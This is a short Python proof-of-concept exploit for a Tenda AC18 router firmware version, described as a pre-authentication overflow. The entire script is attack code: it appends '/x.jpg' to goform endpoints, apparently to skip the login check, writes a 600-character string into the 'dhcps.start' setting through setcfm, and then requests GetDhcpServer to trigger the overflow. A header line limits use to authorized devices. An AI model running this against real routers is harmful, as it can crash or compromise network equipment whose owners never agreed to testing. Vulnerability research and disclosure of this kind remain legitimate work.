#!/usr/bin/env python3
"""Tenda AC18 V15.03.05.19(6318) - pre-auth overflow via dhcps.start.

Writes the CFM key through setcfm, then requests GetDhcpServer.  Only use against a
device you own or are authorized to test.
"""
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"
VALUE = "A" * 600


def get(path):
    with urllib.request.urlopen(BASE + path, timeout=10) as r:
        print(path.split("?")[0], r.status, r.read(80))


if __name__ == "__main__":
    q = urllib.parse.urlencode({"name0": "dhcps.start", "value0": VALUE, "save": "1"})
    get(f"/goform/setcfm/x.jpg?{q}")
    get("/goform/GetDhcpServer/x.jpg")
